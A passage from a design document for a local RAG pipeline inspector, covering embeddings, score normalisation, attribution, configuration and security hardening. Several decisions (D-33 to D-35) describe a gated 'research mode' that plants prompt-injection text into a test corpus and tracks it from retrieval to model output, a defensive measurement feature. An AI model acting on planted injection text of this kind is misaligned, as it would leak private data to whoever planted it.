- Default: `ceil(chars / 4)` per section, labelled "≈".
- Optional exact count: `POST /tokens/count` calls Claude's token counting endpoint for the current system + user strings; UI shows exact vs. estimate and the delta.
- Context-window gauge: estimate ÷ model context window (from config map) with warning at > 80 %.
- **One source per figure (M6).** Every token figure is a `TokenFigure { tokens, source, exact }` from `shared/token-count.ts`. Whether a chunk fits a retrieval budget is decided with the remote pipeline's own counts (§18.8); whether the prompt fits the model's window is decided with the generation provider's counter — the server's tokeniser for a local model, otherwise the estimate above (§19.3). The UI labels each figure with its source and never adds figures from different sources.

---

## 9. Embeddings and cache

### 9.1 Provider abstraction

```ts
interface EmbeddingProvider {
  readonly id: string;           // e.g. "voyage:voyage-3.5"
  readonly dimensions: number;
  embed(texts: string[], kind: "query" | "document"): Promise<number[][]>;
}
```

Implementations: `VoyageEmbeddingProvider` (default — Anthropic's recommended embeddings partner), `OpenAICompatibleEmbeddingProvider` (any `/v1/embeddings` endpoint, e.g. `text-embedding-3-small`, local Ollama), `FakeEmbeddingProvider` (deterministic hash-based vectors for tests and offline demo). Batching (default 64 texts/request), exponential backoff on 429/5xx, 30 s timeout.

**The query must be embedded with the same model the store was built with.** Each adapter config may pin its own `embeddingProvider`; the pipeline warns when the provider id differs from the one recorded in store metadata (where available).

From M6, adapters whose `queryEmbedding` capability is `"remote"` do not use an `EmbeddingProvider` at all (§18.4), and embedding HTTP calls go through the outbound request policy (§12.8.2).

### 9.2 Disk cache

- Location: `.rag-inspector/embeddings-cache.json` (gitignored), configurable.
- Key: `sha256(providerId + "\u0000" + chunkText)` — includes the provider/model id so switching models never returns stale vectors of the wrong dimension (§13, D-05).
- Value: `{ embedding: number[], text, source, providerId, dimensions, createdAt }`.
- In-memory `Map` loaded once at startup; writes batched and flushed atomically (write `*.tmp` then `rename`) after each indexing run, so a crash never corrupts the file.
- Corrupt/unparseable cache → renamed to `*.corrupt-<ts>`, warning logged, start empty.
- Misses are embedded in batches, not one-by-one (the spec's `getOrEmbedChunk` loop is kept as the logical contract; implementation is `getOrEmbedMany`).
- Stats exposed in `/adapters` as `embeddingCache: { hits, misses, entries, bytes }`.

---

## 10. Retrieval analysis

### 10.1 Score normalisation

Single pure function in `shared/normalise.ts`. Output always finite and in [0, 1], 1 = most similar.

| Metric | Native range | Mapping | Notes |
|---|---|---|---|
| `cosine_similarity` | [−1, 1] | `clamp(s, 0, 1)` | Negative = dissimilar → 0 |
| `cosine_distance` | [0, 2] | `clamp(1 − d, 0, 1)` | Chroma `cosine` space |
| `l2` | [0, ∞) | `clamp(1 − d / 2, 0, 1)` | Assumes unit-normalised vectors (d ≤ 2). If Chroma's squared L2: `clamp(1 − d / 4, 0, 1)`; flag `squared: true` |
| `inner_product` | (−∞, ∞) | `clamp((s + 1) / 2, 0, 1)` | Exact for unit vectors; warning emitted once per run if \|s\| > 1 (vectors not normalised) |

Non-finite input → score 0 + warning. Unknown metric → **throws** (the spec's `default: return rawScore` silently passes un-normalised values through; §13, D-02).

`rank_fusion` (M6) is deliberately not a row: a fused score is not a similarity and has no fixed range. Fused rankings use `normaliseFused` (min–max within the run, §18.6); `normaliseScore` still throws for it.

### 10.2 Histogram

`buildHistogram(scores, buckets = 10)` → counts for `[0,0.1), … ,[0.9,1.0]`; score `1.0` lands in the last bucket. Computed server-side for the payload and recomputable client-side. The UI overlays the current threshold as a vertical line and colours buckets accepted/rejected. For a budget-selecting adapter (M6) the bars are marked packed / mixed / dropped and there is no threshold line (§18.9).

### 10.3 Threshold slider — client-side filtering

- Range 0–1, step 0.05 (keyboard arrows step 0.05, shift+arrow 0.1).
- Because adapters over-fetch (`topK × candidateMultiplier`) and return rejected chunks, moving the slider re-partitions the existing candidate set without a network call: `accepted = candidates.filter(c => c.score >= t).slice(0, topK)`.
- The prompt preview and token breakdown are recomputed via `shared/prompt-builder` from the new accepted set.
- **Drift indicator:** when the client threshold or template differs from `payload.request`, PromptPanel shows "Preview — differs from the prompt that produced this response. Re-run to generate with these settings." The response panel is never silently presented as the answer to the preview prompt.
- Slider limitation surfaced in UI: lowering the threshold cannot reveal chunks the store never returned (beyond the over-fetch pool); a hint suggests increasing `candidateMultiplier`.
- **Budget selection (M6).** When the adapter selects by token budget the slider is a budget slider that re-packs the candidates client-side with `shared/pack`, with the same drift indicator and the same limitation (§18.8).

---

## 11. Chunk attribution

### 11.1 Sentence segmentation

`shared/sentences.ts`: `Intl.Segmenter("en", { granularity: "sentence" })` with fallbacks; Markdown list items and code blocks treated as single units; returns `{ text, start, end }` offsets into the response so UI highlighting is exact.

### 11.2 Pass 1 — substring matching

For each sentence × included chunk: find the longest common substring after whitespace/case normalisation; a match of **≥ 20 chars** (configurable) attributes the sentence. Ties → highest-scoring chunk. Confidence = `min(1, 0.6 + 0.4 × matchLen / sentenceLen)`. Implementation: rolling-hash of 20-char windows per chunk for O(total chars) lookup, then extend.

### 11.3 Pass 2 — Claude attribution

- Triggered when `llmPass = "always"`, or `"auto"` and pass 1 attributed < 50 % of sentences.
- Sends numbered chunks + **numbered sentences** (not the raw response — numbering removes the need for Claude to reproduce sentences exactly, which is the main source of mismatches in the spec's prompt).
- Uses **tool use with a JSON schema** (`record_attributions`, sent with `strict: true`) so output is structurally valid; result: `[{ sentence, chunk, confidence: "high"|"medium"|"low" }]` with 1-based numbers as shown in the prompt and `chunk: 0` for "no chunk", mapped to 0-based `chunkIndex | null` and confidence 0.9/0.6/0.3. Integers rather than a nullable field keep the strict schema simple.
- `tool_choice` stays `auto` and the prompt says to call the tool: forced tool choice returns a 400 on Claude Sonnet 5.5, Opus 5.5 and Fable 5.1, and the attribution model is configurable. A response without the tool call counts as malformed (one retry). Content blocks are read by type, since models with adaptive thinking may return thinking blocks first.
- Validation: zod-parse; out-of-range `chunkIndex` → null; unknown `sentenceIndex` dropped; malformed output → one retry, then `attributionStatus: "partial"` with pass-1 results and a warning. Never throws to the user.
- Merge: pass-1 attributions win where present (they are evidence-backed); pass 2 fills the rest.
- Uses a configurable (cheaper/faster) model, default `claude-haiku-5-5`, with **no sampling parameters**: `temperature` other than the default returns a 400 on Haiku 5.5 and other current models. `max_tokens` = min(8192, 1024 + 48 × sentences), leaving room for adaptive thinking.
- Status (`attributionStatus`): `skipped` when attribution is disabled, generation failed or the response is empty; `complete` when the Claude pass succeeded, or was not needed (`auto` with ≥ 50 % quoted), or `never` left no gaps; `partial` when the Claude pass failed or was unavailable but pass 1 attributed something, or `never` left gaps; `failed` when the Claude pass failed and pass 1 attributed nothing.
- **Other providers (M6).** With an OpenAI-compatible provider, pass 2 asks the provider's structured-output capability (`response_format` with the same JSON schema) and reuses the validation above. It is off by default for non-Claude providers, carries a small-model warning when it runs, and follows the content egress rule (§19.4, §12.8.4).

### 11.4 UI presentation

Each included chunk gets a stable colour from a colour-blind-safe palette (Okabe–Ito, by injection index; ≥ ΔE 15 apart under protan/deutan/tritan simulation). Attributed sentences get that background with `opacity = 0.35 + 0.65 × confidence`, applied as a tint of at most 60 % over the panel so body text keeps ≥ 4.5:1 contrast on every colour; a `[n]` badge and the underline style (solid = direct quote, dashed = inferred by Claude) carry the same information without colour; null attribution → gray text; hover/focus shows chunk source, method and confidence and highlights the chunk in Panel 1. A persistent note reads **"Attribution is approximate — LLMs paraphrase and combine sources."** Summary line: "7/10 sentences attributed · 3 from model knowledge".

---

## 12. Cross-cutting concerns

### 12.1 Configuration

Precedence: CLI flags → env vars → `rag-inspector.config.json` → defaults. Validated with zod at startup; invalid config fails fast with a readable message.

| Key | Env | Default |
|---|---|---|
| Port / host | `RPI_PORT` / `RPI_HOST` | `3333` / `127.0.0.1` |
| Claude API key | `ANTHROPIC_API_KEY` | required for generation |
| Generation model | `RPI_MODEL` | `claude-sonnet-5-5` (spec named `claude-sonnet-4-6`; any valid model id works) |
| Attribution model | `RPI_ATTRIBUTION_MODEL` | `claude-haiku-5-5` |
| Embedding provider | `RPI_EMBEDDINGS` + `VOYAGE_API_KEY` / `OPENAI_API_KEY` | `voyage:voyage-3.5` |
| Adapters | config file `adapters[]` | sample in-memory adapter on `fixtures/sample.json` |
| Cache dir | `RPI_CACHE_DIR` | `.rag-inspector` |
| Timeouts | `RPI_*_TIMEOUT_MS` | search 15 s, generation 120 s, attribution 60 s |
| Logging | `LOG_LEVEL`, `RPI_LOG_CONTENT` | `info`; content off |
| Remote access | `--allow-remote`, `allowedHosts` / `RPI_ALLOWED_HOSTS` | off; loopback names only |

Added in M6 and M7 (not in release 0.1.0):

| Key | Env | Default |
|---|---|---|
| Generation provider | `RPI_MODEL` takes a provider id (`claude:<model>`, `openai-chat:<model>`); a bare id means Claude | unchanged |
| OpenAI-compatible provider | config file `generationProviders`; key in `RPI_OPENAI_CHAT_API_KEY` | none; options in §19.2 |
| Remote pipeline token | the variable named by the adapter's `tokenEnv` | required for that adapter; never in the config file; options in §18.2 |
| Local-only mode | `--local-only`, `localOnly` / `RPI_LOCAL_ONLY` | off |
| Private host names | `privateHosts` / `RPI_PRIVATE_HOSTS` | none |
| Plain-HTTP hosts | `insecureHttpHosts` / `RPI_INSECURE_HTTP_HOSTS` | none |
| Research mode (optional, M7) | `--research` **and** config file `research.enabled`; no environment variable | off |

### 12.2 Security

This is a local tool that handles **customer data and credentials**; treat it accordingly.

- Server binds to `127.0.0.1` by default; binding elsewhere requires an explicit flag and logs a warning.
- CORS restricted to the Vite dev origin and same-origin build; `Host` header checked against an allowlist to blunt DNS-rebinding attacks from malicious web pages. The allowlist is `localhost`, `127.0.0.1`, `[::1]` (any port), the bind host, and `allowedHosts` / `RPI_ALLOWED_HOSTS`; anything else gets `403 HOST_NOT_ALLOWED` before CORS or any route runs. The body limit applies to every `POST`.
- Secrets (API keys, Supabase keys, connection strings, and from M6 remote pipeline tokens and an OpenAI-compatible provider key) live server-side only; `/adapters` returns redacted options (`key: "sk-…abcd"`). Secrets never written to logs, payloads, exports or the embedding cache.
- Customer stores accessed read-only; no adapter exposes write operations.
- File adapter: path confinement (§7.5), size limit per file (default 5 MB), extension allowlist. `include` patterns that are absolute or contain `..` are ignored with a warning, since matching is relative to `realpath(root)`.
- Request limits: body ≤ 1 MB, query ≤ 4000 chars, template ≤ 20 000 chars, topK ≤ 50.
- Rendering: all chunk/response text rendered as text nodes (no `dangerouslySetInnerHTML`); Markdown, if added, sanitised. Retrieved chunks are untrusted content and may contain prompt-injection payloads — that is shown to the user, not executed.
- Exports may contain customer data; export dialog states this. Imports are capped at 10 MB and validated against `InspectionPayloadSchema`; a file from another `schemaVersion` is rejected with the version named, and the current view is left unchanged. From M6 the inspector reads versions `"1"` and `"2"` (§18.10).
- Dependencies: `pnpm audit` in CI; lockfile committed.

Added in M6. None of these relaxes a rule above.

- **Inbound.** `POST` routes require `Content-Type: application/json`, and a request whose `Origin` is neither same-origin nor in `corsOrigins` is refused before any route runs, so a page on another site cannot make the browser trigger a run (D-25). Release 0.1.0 does neither; see [issues-and-resolutions.md](./issues-and-resolutions.md). The checks cover every route, including any added later.
- **Outbound.** Calls to operator-configured addresses — remote pipelines, embedding endpoints, model servers — follow one outbound request policy: configured origin only, no redirects, capped responses, HTTPS off loopback (§12.8.2).
- **Local-only mode** refuses every public endpoint, by one definition (§12.8.3).
- **Remote pipelines are private by default.** Their chunks go to a generation provider only when it is on a loopback or private address; nothing is sent to Claude unless the operator opts in (§12.8.4, D-24).
- **New credentials come from the environment only.** A remote pipeline token or provider key in the config file stops start-up (D-21).
- **Model output is inert, in every mode.** The rendering rule above covers responses as well as chunks: the inspector never fetches an image, follows a link or executes anything found in model output or chunk text, in the browser or on the server (D-35).

### 12.3 Error handling

Typed error hierarchy (`AppError` → `AdapterError`, `EmbeddingError`, `GenerationError`, `ValidationError`) mapped centrally in Hono `onError`. Upstream errors are wrapped with the provider name and a remediation hint (e.g. "Chroma returned 404 for collection 'docs' — check the collection name; available: […]").

### 12.4 Observability

- Structured JSON logs (pino) with `requestId`, stage, duration, adapter, model — never prompt/chunk content at `info` level; `debug` level may include content and is opt-in.
  - `request` — method, path, status, `durationMs`, one per HTTP request.
  - `stage_start` / `stage_end` — for `retrieval`, `prompt`, `generation` and `attribution`, with `durationMs`, `ok`, and counts, ids and codes only (adapter, chunk counts, model, token counts, stop reason, error code, attribution status). From M6 also: for remote pipeline runs the profile, API version, index version, candidates per stage, packed count, budget and tokens used; for every run the generation provider id and endpoint class.
  - `stage_content` — query, chunks, prompt and response for each stage. Written only when `LOG_LEVEL=debug` **and** `RPI_LOG_CONTENT=1`; the logger drops these entries otherwise, whatever the level.
  - Every configured secret value (API keys, secret-looking adapter options) is masked in every log line, JSON response and stream event, so an upstream error that echoes a credential cannot leak it. Credential fields (`apiKey`, `key`, `authorization`, …) are censored by path as well.
  - From M6: paths, heading paths and tags from a remote index, planted research text and upstream error body snippets are content. They appear only in `stage_content`.
- Stage timings in every payload (`metadata.*DurationMs`).
- `/health` reports configured adapters, connection status, API key presence (boolean only).

### 12.5 Performance budgets

| Operation | Budget (p95, local) |
|---|---|
| In-memory search, 10k chunks × 1024 dims | < 50 ms (excluding query embedding) |
| Threshold slider → re-render (100 candidates) | < 16 ms (one frame) |
| Template edit → preview update | < 50 ms, debounced 100 ms |
| File adapter cold index, 200 files, cached | < 2 s |
| `/query` overhead excluding upstream calls | < 100 ms |
| Budget slider → re-render (40 candidates) (M6) | < 16 ms (one frame) |
| Remote response validation + mapping, 40 candidates (M6) | < 5 ms |

How they are measured:

- **Node cases** (search, cold index, `/query` overhead) live in `perf/cases.ts`; `pnpm perf` times each after warm-up runs and reports p50/p95. `pnpm perf --check` (a CI job) fails when a p95 is over its budget or more than 25% (and more than 1 ms) slower than `perf/baseline.json`. Each run also times a fixed CPU workload, and the baseline is scaled by the ratio, so a slower CI machine is not read as a regression. A failing case is re-measured twice and keeps its best p95, so one noisy run does not fail the gate. Refresh the baseline with `pnpm perf --update-baseline` after an intended change.
- **Browser cases** (slider, template preview) are Playwright tests in `e2e/performance.spec.ts` against the production build (`vite preview`); development React is several times slower and would measure the wrong thing.

### 12.6 Accessibility

Panels are landmark regions; slider is a native `<input type="range">` with `aria-valuetext`; a stale (drifted) response is shown in greyscale with a dashed border rather than faded, so it stays readable; axe-core scans the empty, running, success, drifted and error states in Playwright; attribution colour is never the only signal (chunk number badge on hover/focus, underline style); WCAG 2.2 AAA where it applies (7:1 text contrast, 44×44 px targets, 3 px focus rings; see FT-09.06 and the CHANGELOG); full keyboard operation of the query → inspect loop.

The requirements for the hybrid views are in §18.15, for the provider views in §19.8 and for research mode in §20.3.

### 12.7 Packaging and release

- `apps/cli` is the published package, `rag-pipeline-inspector`. Its build bundles `apps/server` and the workspace packages into one ESM file (`dist/cli.js`, esbuild) and copies in the built web UI (`dist/web`), the sample store (`dist/fixtures/sample.json`) and `sql/`. npm dependencies (Hono, the Anthropic SDK, pino, zod, the Chroma and PostgREST clients) stay external and are installed with the package.
- In the package, one server serves the API and the UI: built files from `dist/web` (fingerprinted `/assets/*` cached as immutable), and `index.html` for any other page request that has no file extension (SPA fallback). Other unknown paths get a JSON `404 NOT_FOUND`. A production build of the UI calls its own origin; `vite dev` calls `http://127.0.0.1:3333`.
- `pnpm smoke:pack` (CI job `package`) builds, runs `npm pack`, installs the tarball into an empty prefix, starts the binary from an empty directory and checks `/health`, `/`, a client route, an asset and a zero-config query (TC-REL-003).
- Pushing a `v*` tag runs `.github/workflows/release.yml`: the tag must equal the package version; lint, typecheck, tests, audit and the pack smoke test run; the GitHub release gets the tarball and notes from `CHANGELOG.md` plus generated notes. A tag with a `-` is a pre-release. npm publish runs only when an `NPM_TOKEN` secret exists.

### 12.8 Outbound requests, local-only mode and content egress

From M6 the server calls addresses that an operator configures: a remote retrieval pipeline (§18) and an OpenAI-compatible model server (§19). One policy covers those calls and the embedding calls of §9. Sections 18 and 19 refer to it and add no rules of their own.

#### 12.8.1 Endpoint classes

`classifyEndpoint(url, privateHosts)` in `core/net/endpoint.ts` reads the URL and nothing else. It never resolves a name.

| Class | Hosts |
|---|---|
| `loopback` | `localhost`, `127.0.0.0/8`, `::1` |
| `private` | literal addresses in `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `100.64.0.0/10` (the range Tailscale uses) and `fc00::/7`; any host name the operator lists in `privateHosts` |
| `public` | everything else, including every host name that is not listed |

Link-local literals (`169.254.0.0/16`, `fe80::/10`) are refused as destinations in every mode.

#### 12.8.2 Outbound request policy

The policy applies to every call made through `guardedFetch` (`core/net/guarded-fetch.ts`): remote pipeline adapters, embedding providers, and OpenAI-compatible generation providers with their tokeniser and properties endpoints. Calls made by vendor clients (the Anthropic SDK, the Chroma and PostgREST clients) keep their own transport; rule 1 and §12.8.3 apply to them as well.

| # | Rule |
|---|---|
| 1 | **Destinations come from configuration only.** No request field, response, chunk or model output can name or change one. |
| 2 | **One allowed origin per endpoint.** Each `guardedFetch` is built with one scheme, host and port. A call to any other origin throws before a socket is opened. Paths are constants. |
| 3 | **No redirects.** Calls use `redirect: "manual"`; any 3xx is an error, so a credential is never presented to a second host. |
| 4 | **HTTPS off loopback.** `http:` is accepted for a loopback host, or for a host listed in `insecureHttpHosts`, which adds a warning to every run. Certificate verification cannot be turned off; a private CA is supported the standard way (`NODE_EXTRA_CA_CERTS`). |
| 5 | **Responses are untrusted.** A body is read as a stream and aborted at a byte cap whatever `Content-Length` says. The content type is checked, and JSON is validated with zod before use. |
| 6 | **Timeouts and cancellation.** Each call has a deadline composed with the caller's `AbortSignal`; a client disconnect cancels it. |
| 7 | **Fixed headers.** `Content-Type`, `Accept`, `User-Agent: rag-pipeline-inspector/<version>`, `Authorization` when the endpoint has a credential, the trace header (§12.8.5), and configured `extraHeaders` whose names match `x-[a-z0-9-]{1,48}`. No cookies. No header value is ever derived from a query, chunk, prompt or response. |
| 8 | **Credentials for endpoints added from M6 come from the environment only**, and must be at least 16 characters, because the scrubber (§12.4) masks only values of 8 characters or more. They are sent only as `Authorization` to the allowed origin. |
| 9 | **No environment proxy.** `HTTP_PROXY` and `HTTPS_PROXY` are not used for these calls. |

Moving the embedding client (`core/embeddings/http.ts`) onto `guardedFetch` tightens one case that release 0.1.0 allows: a plain-`http:` `OPENAI_BASE_URL` on a host that is not loopback now needs that host in `insecureHttpHosts`.

#### 12.8.3 Local-only mode

There is one definition, used by every part of the system: **with `localOnly: true` (`--local-only`, `RPI_LOCAL_ONLY=1`), no query, chunk, prompt or response is sent to an endpoint whose class is `public`.**

- It is checked at start-up for every endpoint that receives content: generation and attribution providers, embedding providers, remote pipeline URLs, and Chroma and Supabase URLs. A public endpoint stops start-up with a message naming `localOnly` and the adapter or provider.
- It is checked again for each request: a `model` that selects a public provider is refused with `403 LOCAL_ONLY_VIOLATION`.
- The Claude API and Voyage AI are public, so they cannot be used under local-only. That is the point of the mode.
- `/health` and a start-up log line report `localOnly` and each endpoint's class. They give the class only, never the URL.
- It does not change the server's own bind address or the `Host` check (§12.2).

"Local" means the operator's own network: loopback and private addresses. To keep everything on one machine, configure loopback endpoints only.

#### 12.8.4 Content egress rule for remote pipelines

A remote pipeline usually fronts a private index, so its adapter carries a rule of its own. The rule holds whether or not local-only mode is on.

| `generation` option | Behaviour |
|---|---|
| `"private"` (default) | Chunks are sent to the generation provider only when that provider's endpoint is `loopback` or `private`. Otherwise the run stops after prompt construction with `response.skipped = { reason: "provider_not_private" }`. With Claude as the provider, nothing is sent to Claude. |
| `"skip"` | Retrieval and prompt construction only: `response.skipped = { reason: "adapter_retrieval_only" }`. |
| `"any"` | The normal flow with any configured provider. This is the operator's explicit decision to send the chunks to a hosted model. Local-only mode still applies. |

A skipped run makes no generation, attribution or token-count call. Attribution pass 2 (§11.3) follows the same rule as generation, because it sends the same chunks.

#### 12.8.5 Trace id

Each run's `id` (§6.3) is also its trace id. An endpoint that sets `traceHeader` (for example `"x-jalingo-trace-id"`) receives the id under that header name on every call made for the run: the remote pipeline's search call, and the generation provider's chat, attribution and tokenise calls. Records on the far side can then be joined with the inspector's payload.

Health and connect calls carry no trace header. An endpoint without `traceHeader` receives none, and the Claude API never receives one.

---

## 13. Architectural decisions and spec corrections

D-01 to D-15 belong to release 0.1.0. D-16 to D-27 belong to §18, D-28 to D-32 and D-37 to §19, D-33 to D-35 to §20; D-21, D-22 and D-36 are shared (§12.8).

| ID | Decision | Rationale |
|---|---|---|
| **D-01** | **Embeddings go through a pluggable `EmbeddingProvider`, default Voyage AI.** | The spec refers to "Claude's embeddings API"; Anthropic does not offer a first-party embeddings endpoint and recommends Voyage AI. The spec also names `text-embedding-3-small` (OpenAI). An abstraction supports both plus local/fake providers, and — crucially — lets the user match the model their store was built with. |
| **D-02** | `normaliseScore` clamps every branch to [0,1], adds `cosine_distance`, and throws on unknown metrics. | Spec version leaves `inner_product` unclamped and passes unknown metrics through un-normalised, breaking the "0–1 regardless of store" guarantee. |
| **D-03** | Chroma scores are treated as **distances** and mapped based on the collection's `hnsw:space`. | Spec states Chroma returns cosine similarity; `collection.query()` returns distances (default space is L2). Treating distance as similarity would invert rankings shown to the user. |
| **D-04** | Supabase RPC called with `match_threshold: -1`, ordering by distance in SQL, cosine similarity clamped (not rescaled) by default. | `> 0` in the spec silently drops negatively-similar rows, hiding rejected candidates; rescaling would make unrelated chunks look 0.5-relevant. |
| **D-05** | Embedding cache key includes provider/model id. | Spec keys by content hash only; changing models would return vectors of the wrong model/dimension. |
| **D-06** | Prompt builder, normaliser, token estimator and histogram live in a shared isomorphic package. | Guarantees client-side previews equal server behaviour (§3.1). |
| **D-07** | Adapters over-fetch `topK × 3` candidates. | Without over-fetch there are no rejected chunks to show and the slider can only remove chunks, never add them. |
| **D-08** | Client-side preview drift is explicitly flagged. | Slider/template edits change the preview without re-generating; presenting the old response beside a new prompt would mislead the diagnosis. |
| **D-09** | Attribution pass 2 uses numbered sentences + tool-use JSON schema. | Removes exact-sentence-reproduction failures and JSON parse failures inherent in the free-text prompt. |
| **D-10** | Pipeline is fail-soft after retrieval. | Diagnosis tool: a payload with chunks + prompt but a generation error is still useful. |
| **D-11** | `/query` returns a single JSON payload; SSE is an additive endpoint. | Keeps the MVP contract simple and testable while allowing progressive rendering later. |
| **D-12** | Session history and compare are client-side (`localStorage`), capped at 10 payloads / ~5 MB. | No server persistence needed; keeps customer data on the engineer's machine. |
| **D-13** | Generation model is configuration, not code. | Model ids change; the spec's id is honoured if configured, default is the current Sonnet. |
| **D-14** | Attribution pass 2 sends no `temperature` and uses `tool_choice: auto` with a strict tool, retrying once when the tool is not called. | The backlog asked for temperature 0 and a forced tool call. Current models reject both (Haiku 5.5 rejects non-default sampling parameters; Sonnet/Opus 5.5 reject forced tool choice), so the call would 400 on the default model. The strict schema keeps the output structurally valid. |
| **D-15** | Performance budgets use a small p95 harness (`perf/`) rather than `vitest bench`. | The test plan named Vitest bench, but it reports mean and p99 rather than the p95 the budgets are written in, and has no machine-independent baseline. The harness reports p95, scales baselines by a calibration loop and re-measures before failing. |
| **D-16** | **A remote retrieval pipeline is an adapter kind (`remote-pipeline`) with per-API profiles, not a second orchestrator.** | The orchestrator and UI stay adapter-agnostic (quality goal #3). A profile holds one API's paths, wire schema and mapping, so a second pipeline is one file and a registry entry; JALINGO is the first profile, not a special case. |
| **D-17** | The inspector never embeds the query for a remote pipeline; the adapter has no `EmbeddingProvider`. | `runInspection()` has no embedding stage — embedding was always private to each adapter — so there is nothing to skip in the orchestrator. Embedding again would use a model other than the index's and send the query to a third party the remote pipeline avoids. |
| **D-18** | The selection rule is a capability. With `selection: "budget"`, packed = accepted and dropped = rejected with a reason; `threshold` and `topK` are not applied; contract invariants 3 and 4 are replaced by 3′ and 4′ and 8 is added. | The remote packer decides, and the inspector's job is to show that decision faithfully (quality goal #1). Applying a threshold or Top K on top would display a context the remote pipeline never builds. |
| **D-19** | For a fused ranking, `score` is the min–max of the final fused score within the run's candidate set, labelled "relative fused score"; stage scores (BM25, cosine) are shown raw and never folded into it. | RRF values are not similarities and sit within a few thousandths of each other. Min–max needs no knowledge of k, list count or boost bounds, preserves order and ties, and keeps invariants 1–2 and every existing score component usable. Its cost — relative to the run, not comparable across runs — is stated in the UI rather than hidden. SQLite BM25 is unbounded and negative; any 0–1 mapping would invent a scale. |
| **D-20** | The budget slider re-packs client-side with a shared packer that follows the rule the remote API declares, and every run is checked against the remote packed set. | Mirrors D-07/D-08: exploration without re-querying, with drift flagged. Unlike the threshold partitioner, the real packer is not the inspector's code, so a per-run conformance check decides whether previews are labelled exact or approximate (quality goal #4). |
| **D-21** | Credentials for endpoints added from M6 — a remote pipeline token (`tokenEnv`), an OpenAI-compatible provider key — are read from the environment only; one in the config file stops start-up; values under 16 characters are refused. | Existing adapter credentials live in `options`, which is acceptable for an anon key and not for a token to a private index. Env-only makes committing it impossible. The length floor exists because the scrubber does not mask values under 8 characters. |
| **D-22** | All outbound calls to operator-configured addresses follow one policy through `guardedFetch` (§12.8.2): one allowed origin per endpoint, no redirects, capped streamed body, HTTPS off loopback, fixed headers, no switch to disable certificate verification. | The server now calls operator-configured, sometimes non-loopback URLs, some with a credential. An allowlist of configured origins and refusing redirects mean no response and no request field can send a credential or the server elsewhere; the cap and schema bound what a hostile or broken response can do. One policy for remote pipelines, embedding endpoints and model servers is easier to test than one each, and cannot drift. |
| **D-23** | `schemaVersion` is the one version of every file the inspector writes. From M6 every payload is written as `"2"`, which is version 1 plus optional members; the importer and history read `"1"` and `"2"`. | New values (`remote-pipeline`, `rank_fusion`, a non-Claude provider id) would fail or mislead an older build reading them under version 1; a bump makes older builds reject the file by name, which is what the field is for. One writer and one number are simpler than a version per feature, and version 1 files stay readable. |
| **D-24** | Chunks from a `remote-pipeline` adapter go to a generation provider only when its endpoint is loopback or private (`generation: "private"`, the default); `"any"` opts in to hosted models and `"skip"` turns generation off. | The first target is a private vault served by a local model. Sending its notes to a hosted API must be a decision, not a default (quality goal #5). The same default lets a private pipeline and a local model work together with nothing sent to Claude, and retrieval and prompt inspection need no generation at all. |
| **D-25** | `POST` routes require `Content-Type: application/json`, and requests with a foreign `Origin` are refused before routing. | In release 0.1.0 a page on any site can send a `text/plain` `POST /query` to the loopback port: the Host allowlist passes (it is not a rebinding attack), CORS only stops the page reading the reply, and `c.req.json()` parses the body. With a private index attached, a blind cross-site query is no longer acceptable. |
| **D-26** | No new error codes or routes for remote pipelines. | Every failure fits `ADAPTER_CONNECT_FAILED`, `RETRIEVAL_FAILED`, `UPSTREAM_TIMEOUT`, `RATE_LIMITED` or `VALIDATION_ERROR` with a specific message and hint (§18.13). The UI's error handling and the stream contract are untouched. |
| **D-27** | Tests use a deterministic TypeScript reference pipeline behind a fake server, plus responses recorded from a seeded vault. | The fake keeps every suite offline and reproducible; the recordings are the only check that the profile and packer match the real Go implementation. Recording only from the seeded vault keeps personal notes out of the repository. |
| **D-28** | Generation and attribution depend on a `GenerationProvider` interface; the Claude client is wrapped, not rewritten, and a bare model id still means Claude. | Adds an OpenAI-compatible backend as one provider while keeping the Claude path byte-for-byte identical, release 0.1.0 configuration valid and the pipeline contract unchanged. |
| **D-29** | For an OpenAI-compatible provider, fidelity is guaranteed only up to the JSON sent; the chat-template boundary is stated in the UI. | A server that applies its own Jinja template tokenises text the inspector never sees; claiming token-level fidelity would be dishonest (quality goal #4). |
| **D-30** | Every token figure names its source. Packing uses the remote pipeline's per-chunk counts; context headroom uses the generation provider's counter (`/tokenize` and `/props` for a local server, else the estimate); the two are never mixed, and a prompt over the window is not sent. | A budget slider and a context gauge that silently used different tokenisers would disagree with no explanation. An 8k-context local model truncates silently; a count from its own tokeniser and a hard stop beat a wrong estimate and a half-processed prompt. The count is labelled inexact because the chat template adds tokens it does not include. |
| **D-31** | Attribution pass 2 uses the configured provider's structured-output capability (Anthropic tool use or OpenAI `json_schema`); pass 1 is unchanged and pass 2 is off by default for non-Claude providers. | Reuses the strict-schema parsing path across backends while sparing a 3 tok/s model a slow, noisy second call unless asked. |
| **D-32** | Local-only mode has one definition for every endpoint — generation, embedding, remote pipelines and stores: no content goes to an endpoint classed `public`. A host name is private only when the operator lists it. | Prevents vault content leaving the operator's network through a mistyped base URL. The inspector will not resolve names to guess privacy, and one classifier for every caller means the mode cannot hold for one kind of endpoint and not another. |
| **D-33** | Research mode is doubly gated (`--research` AND `research.enabled`), forces local-only, and plants only into a corpus marked with a `.rag-inspector-test-corpus` sentinel; it is optional. | Keeps a security-research feature inert and impossible to point at a real vault by accident. |
| **D-34** | Research mode is observe-only: its outcome ladder and exports describe only planted → retrieved → delivered → emitted shape, and it builds no exfiltration endpoint or listener. | The inspector cannot see tool execution, egress or DNS; an honest boundary joins to an external proxy or listener on a trace id rather than faking a full oracle. |
| **D-35** | The inspector never fetches images, follows links or executes tool-call-shaped text from model output, in any mode; research exports apply CSV formula protection and fence hostile text. | A reporting tool for exfiltration must itself be an inert sink, or it becomes the vulnerability it measures. |
| **D-36** | A run's `id` is its trace id, sent under an operator-named header to endpoints that ask for it: the remote search call and the generation, attribution and tokenise calls. | Retrieval and generation records on the far side join with the inspector's payload on one value, without a new payload field. The header name is configuration, its value is an id and never content, and endpoints that do not ask receive nothing. |
| **D-37** | Comparing two providers runs each side normally and checks that the two prompts are byte-identical, rather than re-generating from chunks the browser sends back. | The server only ever sends a prompt it built from chunks it retrieved, so no request field carries chunk text or a prompt and quality goal #1 needs no exception. Retrieval is deterministic for a fixed index, and the equality check says so when it is not. |

---

## 14. Testing strategy (summary)

Full plan with cases linked to backlog epics/features/tasks: [`test-plan.json`](./test-plan.json).

| Level | Tooling | Focus |
|---|---|---|
| Unit | Vitest | Normaliser, histogram, prompt builder, tokens, sentences, chunker, substring pass, cache, schemas |
| Contract | Vitest, parameterised | Every adapter against the invariants in §6.1, or §18.5's set for budget selection |
